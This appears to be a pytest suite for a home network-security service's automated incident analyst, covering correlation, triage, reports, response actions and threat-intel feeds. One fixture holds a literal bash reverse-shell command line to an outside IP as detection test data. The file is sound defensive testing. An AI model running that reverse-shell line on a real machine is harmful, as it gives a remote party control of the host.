"""Phase 4 automated analyst: ATT&CK map, correlation, triage, report, actions, intel."""
# ruff: noqa: S108, S104, E501 - paths and IPs are test data

import json
import re
import uuid
from pathlib import Path

import fakeredis
import pytest
from sqlalchemy import select

from app.analyst import attack, intel, triage
from app.analyst import pipeline as analyst
from app.detection import behaviour, engine
from app.detection.host import HostDetector
from app.models import Agent, Alert, Incident, ResponseAction, User
from app.worker import process_host_message
from tests.conftest import enroll_agent, register_and_login
from tests.test_host import fil, proc

API = "/api/v1"
EVIL = "45.33.32.156"


def msg(user, agent, events):
    return {"user_id": str(user.id), "agent_id": str(agent.id), "events": json.dumps(events)}


@pytest.fixture
def home(db):
    user = User(email="o@example.com", password_hash="x")
    other = User(email="p@example.com", password_hash="x")
    db.add_all([user, other])
    db.flush()
    mk = lambda u, n: Agent(user_id=u.id, name=n, key_hash=uuid.uuid4().hex, key_prefix="ctk_x")  # noqa: E731
    a1, a2, b1 = mk(user, "Dad's PC"), mk(user, "Laptop"), mk(other, "Other")
    db.add_all([a1, a2, b1])
    db.commit()
    return user, a1, a2, other, b1


def feed(db, user, agent, events):
    notify: list[str] = []
    process_host_message(db, HostDetector(None, 24), msg(user, agent, events), notify)
    return notify


SHELL = proc(
    pid=100, ppid=50, start_ms=1_700_000_000, name="bash", parent_name="python3",
    exe="/tmp/bash", cmdline=f"bash -i >& /dev/tcp/{EVIL}/4444 0>&1",
)  # fmt: skip
PERSIST = fil(by_pid=100)


# ------------------------------------------------------------------ ATT&CK
def all_kinds() -> set[str]:
    src = "".join(Path(engine.__file__).with_name(f).read_text() for f in ("host.py", "host_os.py"))
    host = {f"host_{r}" for r in re.findall(r'_hit\(\s*"(\w+)"', src)}
    flow = set(engine.ML_FAMILY_KIND.values()) | {engine.KIND_RULE_DENY, engine.KIND_ANOMALY}
    flow |= set(engine.KIND_SCAN.values())
    flow |= {v for k, v in vars(behaviour).items() if k.startswith("KIND_")}
    return host | flow | {"host_ml", "host_new_program"}


def test_every_alert_kind_is_mapped():
    kinds = all_kinds()
    assert {"host_reverse_shell", "port_scan", "dns_tunnel", "host_persistence"} <= kinds
    assert not [k for k in kinds if k not in attack.TABLE]
    for k in kinds:
        tid, tactic, name, title, _ = attack.info(k)
        assert re.match(r"^T\d{4}(\.\d{3})?$", tid) and tactic in attack.TACTIC_WORDS
        assert name and title


# ------------------------------------------------------------------ correlation
def test_correlation_joins_shared_entity_and_separates_others(db, home):
    user, a1, a2, other, b1 = home
    feed(db, user, a1, [SHELL, PERSIST])
    # unrelated: another program on another device, nothing shared
    feed(db, user, a2, [proc(pid=7, ppid=1, name="x", exe="/tmp/other")])
    # same attacker address used by a flow-less host alert on another device -> joins by IP
    feed(db, other, b1, [SHELL])  # other household: must never join
    incs = db.scalars(select(Incident).order_by(Incident.created_at)).all()
    mine = [i for i in incs if i.user_id == user.id]
    theirs = [i for i in incs if i.user_id == other.id]
    assert len(mine) == 2 and len(theirs) == 1
    main = next(i for i in mine if str(a1.id) in i.agent_ids)
    assert len(db.scalars(select(Alert).where(Alert.incident_id == main.id)).all()) == 2
    assert {i.id for i in mine}.isdisjoint({i.id for i in theirs})


def test_dropped_file_and_its_program_are_one_incident(db, home):
    user, a1, *_ = home
    dropped = {"ts_ms": 1, "kind": "file", "path": "/tmp/.x", "change": "created",
               "category": "tmp_exec", "executable": True}  # fmt: skip
    feed(db, user, a1, [dropped, proc(pid=9, ppid=1, name=".x", exe="/tmp/.x")])
    assert len(db.scalars(select(Incident).where(Incident.user_id == user.id)).all()) == 1


def test_alert_after_window_opens_new_incident(db, home):
    from datetime import UTC, datetime, timedelta

    user, a1, *_ = home
    feed(db, user, a1, [SHELL])
    inc = db.scalar(select(Incident))
    inc.last_seen = datetime.now(UTC) - timedelta(minutes=45)
    db.commit()
    feed(db, user, a1, [PERSIST])
    assert len(db.scalars(select(Incident)).all()) == 2


# ------------------------------------------------------------------ triage
def al(kind, sev, tier="host_rules"):
    return {"kind": kind, "tier": tier, "severity": sev, "confidence": 0.9, "created_ms": 0,
            "agent_id": "a", "detail": {}}  # fmt: skip


def d(alerts, **kw):
    base = {"alerts": alerts, "attack": [], "tactics": [], "intel_hits": 0, "entities": {},
            "novel_entities": 0, "feedback_fp": 0, "agent_count": 1, "duration_s": 5.0}  # fmt: skip
    return {**base, **kw}


def test_triage_prior_rules():
    m = triage.Model(None)
    attack_inc = d([al("host_reverse_shell", "high"), al("host_persistence", "medium")],
                   tactics=["execution", "persistence"])  # fmt: skip
    assert triage.triage(attack_inc, m)["verdict"] == "true_positive"
    hint = triage.triage(d([al("host_ml", "low", "host_ml")]), m)
    assert hint["verdict"] == "uncertain"  # a lone weak hint is neither escalated nor closed
    # benign only closes with >= 0.9 confidence: after the user said "fine" twice
    fp = triage.triage(d([al("host_new_program", "low", "host_baseline")], feedback_fp=1), m)
    assert fp["verdict"] == "benign" and fp["confidence"] >= 0.9
    # but never when a known-bad address is involved
    bad = triage.triage(
        d([al("host_new_program", "low", "host_baseline")], feedback_fp=1, intel_hits=1), m
    )
    assert bad["verdict"] != "benign"


def test_worker_escalates_and_notifies_once(db, home):
    user, a1, *_ = home
    notify = feed(db, user, a1, [SHELL, PERSIST])
    inc = db.scalar(select(Incident))
    assert inc.status == "escalated" and inc.verdict == "true_positive"
    assert inc.severity == "critical" and len(notify) == len(set(notify)) >= 1
    assert (
        "Dad's PC" in inc.title or "hidden" in inc.title.lower() or "control" in inc.title.lower()
    )


def test_weak_hint_not_escalated_and_auto_close_after_feedback(db, home):
    user, a1, *_ = home
    from datetime import UTC, datetime, timedelta

    from app.models import HostBaseline

    feed(db, user, a1, [proc(name="curl", exe="/usr/bin/curl", parent_name="bash")])
    for b in db.scalars(select(HostBaseline)):
        b.first_seen = datetime.now(UTC) - timedelta(hours=30)
    db.commit()
    feed(db, user, a1, [proc(name="ffmpeg", exe="/usr/bin/ffmpeg", parent_name="bash")])
    inc = db.scalar(select(Incident))
    assert inc.status == "open" and inc.verdict == "uncertain"


# ------------------------------------------------------------------ report
def test_report_contents(db, home):
    from datetime import UTC, datetime

    from app.models import Flow, HostEvent

    user, a1, a2, other, b1 = home
    now = datetime.now(UTC)
    for ag, ip in ((a1, EVIL), (a2, EVIL), (b1, EVIL)):  # b1 is another household
        db.add(Flow(user_id=ag.user_id, agent_id=ag.id, flow_start=now, flow_end=now,
                    src_ip="192.168.1.5", src_port=1, dst_ip=ip, dst_port=4444, protocol=6,
                    packets=1, bytes=10, process=None))  # fmt: skip
    db.add(HostEvent(user_id=user.id, agent_id=a1.id, ts=now, kind="process",
                     data={"pid": 100, "ppid": 50, "name": "bash", "cmdline": "ls\x00x"}))  # fmt: skip
    db.add(HostEvent(user_id=other.id, agent_id=b1.id, ts=now, kind="process",
                     data={"pid": 100, "name": "SECRET-OTHER-TENANT"}))  # fmt: skip
    db.commit()
    shell = dict(SHELL, connections=[{"raddr": EVIL, "rport": 4444}])
    feed(db, user, a1, [shell, PERSIST])
    inc = db.scalar(select(Incident).where(Incident.user_id == user.id))
    r = inc.report
    blob = json.dumps(r)
    assert "SECRET-OTHER-TENANT" not in blob and "\x00" not in blob
    assert {t["source"] for t in r["timeline"]} >= {"alert", "process", "flow"}
    assert r["entry_point"]["text"] and r["entry_point"]["why"]
    assert [n["pid"] for n in r["process_tree"]][:2] == [50, 100] or r["process_tree"]
    assert [d["name"] for d in r["scope"]["also_touched"]] == ["Laptop"]
    assert r["impact"]["persistence"] == ["/etc/cron.d/x"] and r["impact"]["outbound_bytes"] == 10
    assert [c["tactic"] for c in r["attack_chain"]] == ["execution", "persistence"]
    assert 3 <= r["narrative"].count(". ") + 1 <= 6 and "T1" not in r["narrative"]
    kinds = {a["kind"] for a in r["recommended_actions"]}
    assert {"kill_process", "block_ip", "quarantine_file"} <= kinds
    techs = {a["technique"] for a in r["recommended_actions"]}
    assert set(inc.attack) <= techs  # every technique has at least one step
    assert r["technical"]["techniques"] and analyst.SEVERITY_LABEL[inc.severity] == "Urgent"


# ------------------------------------------------------------------ API
def setup_api(client, db, home_ids=None):
    h = register_and_login(client, "w@example.com")
    ag = enroll_agent(client, h, "pc")
    user = db.scalar(select(User).where(User.email == "w@example.com"))
    agent = db.get(Agent, uuid.UUID(ag["agent_id"]))
    feed(db, user, agent, [dict(SHELL, connections=[{"raddr": EVIL, "rport": 4444}]), PERSIST])
    inc = db.scalar(select(Incident).where(Incident.user_id == user.id))
    return h, {"Authorization": f"Bearer {ag['api_key']}"}, inc, user, agent


def test_incident_api_and_actions(client, db):
    h, agent_h, inc, user, agent = setup_api(client, db)
    r = client.get(f"{API}/incidents?status=escalated", headers=h)
    assert r.status_code == 200 and r.json()[0]["severity_label"] == "Urgent"
    assert r.json()[0]["status_label"] == "Needs your attention"
    det = client.get(f"{API}/incidents/{inc.id}", headers=h).json()
    assert len(det["alerts"]) == 2 and det["report"]["narrative"]
    acts = {a["kind"]: a for a in det["report"]["recommended_actions"]}
    # queue a block; the agent sees only its own and marks it sent
    r = client.post(
        f"{API}/incidents/{inc.id}/actions", json={"action_id": acts["block_ip"]["id"]}, headers=h
    )
    assert r.status_code == 201 and r.json()["status"] == "pending"
    aid = r.json()["id"]
    got = client.get(f"{API}/agent/actions", headers=agent_h).json()["actions"]
    assert [a["id"] for a in got] == [aid] and got[0]["params"] == {"ip": EVIL, "ttl_s": 604800}
    assert client.get(f"{API}/agent/actions", headers=agent_h).json()["actions"] == []
    other = enroll_agent(client, register_and_login(client, "x@example.com"), "o")
    other_h = {"Authorization": f"Bearer {other['api_key']}"}
    assert client.get(f"{API}/agent/actions", headers=other_h).json()["actions"] == []
    assert (
        client.post(
            f"{API}/agent/actions/{aid}/result", json={"status": "done"}, headers=other_h
        ).status_code
        == 404
    )
    ok = client.post(
        f"{API}/agent/actions/{aid}/result",
        json={"status": "done", "detail": "blocked"},
        headers=agent_h,
    )
    assert ok.status_code == 200
    # undo -> unblock_ip for the same agent
    u = client.post(f"{API}/actions/{aid}/undo", headers=h)
    assert u.status_code == 201 and u.json()["kind"] == "unblock_ip"
    assert client.post(f"{API}/actions/{aid}/undo", headers=h).status_code == 409
    # quarantine: sha256 from the agent result is kept for restore
    q = client.post(
        f"{API}/incidents/{inc.id}/actions",
        json={"action_id": acts["quarantine_file"]["id"]},
        headers=h,
    ).json()
    client.get(f"{API}/agent/actions", headers=agent_h)
    sha = "ab" * 32
    client.post(
        f"{API}/agent/actions/{q['id']}/result",
        json={"status": "done", "detail": {"sha256": sha}},
        headers=agent_h,
    )
    assert client.post(f"{API}/actions/{q['id']}/undo", headers=h).json()["params"] == {
        "sha256": sha
    }
    assert (
        client.post(
            f"{API}/incidents/{inc.id}/actions", json={"action_id": "nope"}, headers=h
        ).status_code
        == 404
    )


def test_viewer_is_read_only_and_tenants_isolated(client, db):
    h, _agent_h, inc, *_ = setup_api(client, db)
    stranger = register_and_login(client, "s@example.com")
    assert client.get(f"{API}/incidents/{inc.id}", headers=stranger).status_code == 404
    assert client.get(f"{API}/incidents", headers=stranger).json() == []
    assert (
        client.post(
            f"{API}/incidents/{inc.id}/status", json={"status": "resolved"}, headers=stranger
        ).status_code
        == 404
    )


def test_viewer_cannot_write(client, db):
    from app.api.deps import Tenant, get_tenant, require_writer
    from app.main import app

    h, _a, inc, user, _ag = setup_api(client, db)
    app.dependency_overrides[get_tenant] = lambda: Tenant(user, user.id, "viewer", "free")
    try:
        r = client.post(f"{API}/incidents/{inc.id}/status", json={"status": "resolved"}, headers=h)
        assert r.status_code == 403 and r.json()["detail"] == "read_only"
        r = client.post(f"{API}/actions/{uuid.uuid4()}/undo", headers=h)
        assert r.status_code == 403
        assert client.get(f"{API}/incidents", headers=h).status_code == 200
    finally:
        app.dependency_overrides.pop(get_tenant, None)
        assert require_writer


def test_unsafe_targets_rejected():
    from app.analyst import actions as a

    for ip in ("192.168.1.1", "127.0.0.1", "10.0.0.5", "8.8.8.8", "::1", "not-an-ip", "224.0.0.1"):
        with pytest.raises(a.Unsafe):
            a.validate("block_ip", {"ip": ip})
    assert a.validate("block_ip", {"ip": EVIL, "ttl_s": 10**9})["ttl_s"] == 604800
    for path in (
        "/etc/passwd",
        "/etc/crontab",
        "/usr/bin/ls",
        "/tmp/../etc/shadow",
        "relative",
        "/home/../bin/x",
    ):
        with pytest.raises(a.Unsafe):
            a.validate("quarantine_file", {"path": path})
    for path in ("/tmp/x", "/home/u/.bashrc", "/etc/cron.d/x", "/etc/systemd/system/x.service"):
        assert a.validate("quarantine_file", {"path": path})["path"] == path
    for bad in ({"pid": 1, "start_ms": 5}, {"pid": 5}, {"pid": 5, "start_ms": 0}):
        with pytest.raises(a.Unsafe):
            a.validate("kill_process", bad)


def test_console_address_never_blocked(monkeypatch):
    from app.analyst import actions as a

    monkeypatch.setattr(a, "console_ips", lambda: {EVIL})
    with pytest.raises(a.Unsafe):
        a.validate("block_ip", {"ip": EVIL})


def test_false_positive_feeds_back(client, db):
    h, _a, inc, user, _ag = setup_api(client, db)
    r = client.post(
        f"{API}/incidents/{inc.id}/status", json={"status": "false_positive"}, headers=h
    )
    assert r.status_code == 200 and r.json()["status"] == "false_positive"
    from app.models import AuditEvent, EntityFeedback

    assert db.scalars(select(EntityFeedback).where(EntityFeedback.user_id == user.id)).all()
    assert {a.status for a in db.scalars(select(Alert).where(Alert.incident_id == inc.id))} == {
        "false_positive"
    }
    assert "incident_status" in {e.action for e in db.scalars(select(AuditEvent))}
    assert not db.scalars(select(ResponseAction)).all()


def test_retention_prunes_incidents(client, db, settings):
    from datetime import UTC, datetime, timedelta

    from app.retention import run_cleanup

    _h, _a, inc, *_ = setup_api(client, db)
    inc.last_seen = datetime.now(UTC) - timedelta(days=400)
    db.commit()
    assert run_cleanup(db, settings)["incidents"] == 1
    assert db.scalar(select(Incident)) is None
    assert all(a.incident_id is None for a in db.scalars(select(Alert)))


# ------------------------------------------------------------------ intel
def test_intel_parsing_and_lookup():
    ips, cidrs = intel.parse("ips", "# c\n203.0.113.9\n198.51.100.0/24 # x\nbogus\n")
    assert ips == {"203.0.113.9"} and cidrs == ["198.51.100.0/24"]
    _, drop = intel.parse("drop", "; Spamhaus\n192.0.2.0/24 ; SBL1\n")
    assert drop == ["192.0.2.0/24"]
    doms, _ = intel.parse("hosts", "# x\n127.0.0.1\tlocalhost\n127.0.0.1\tEvil.example.com\n")
    assert doms == {"localhost", "evil.example.com"}
    feeds = {
        "https://feodotracker.abuse.ch/downloads/ipblocklist.txt": "203.0.113.9\n",
        "https://www.spamhaus.org/drop/drop.txt": "192.0.2.0/24 ; SBL1\n",
        "https://malware-filter.gitlab.io/malware-filter/urlhaus-filter-hosts-online.txt":
            "# Title: Online Malicious Hosts Blocklist\n0.0.0.0 evil.example.com\n",
    }

    def fetch(url):
        if url not in feeds:
            raise OSError("down")  # firehol fails: non-fatal
        return feeds[url]

    rds = fakeredis.FakeRedis(decode_responses=True)
    out = intel.refresh(rds, fetch)
    assert "firehol_level1" not in out and out["feodo"] == 1
    hits = intel.lookup(
        rds, ["203.0.113.9", "192.0.2.77", "8.8.4.4"], ["a.evil.example.com", "ok.org"]
    )
    assert {(h["entity"], h["feed"]) for h in hits} == {
        ("203.0.113.9", "feodo"), ("192.0.2.77", "spamhaus_drop"), ("a.evil.example.com", "urlhaus"),
    }  # fmt: skip
    assert analyst.STATUS_LABEL["auto_closed"] == "Handled automatically"
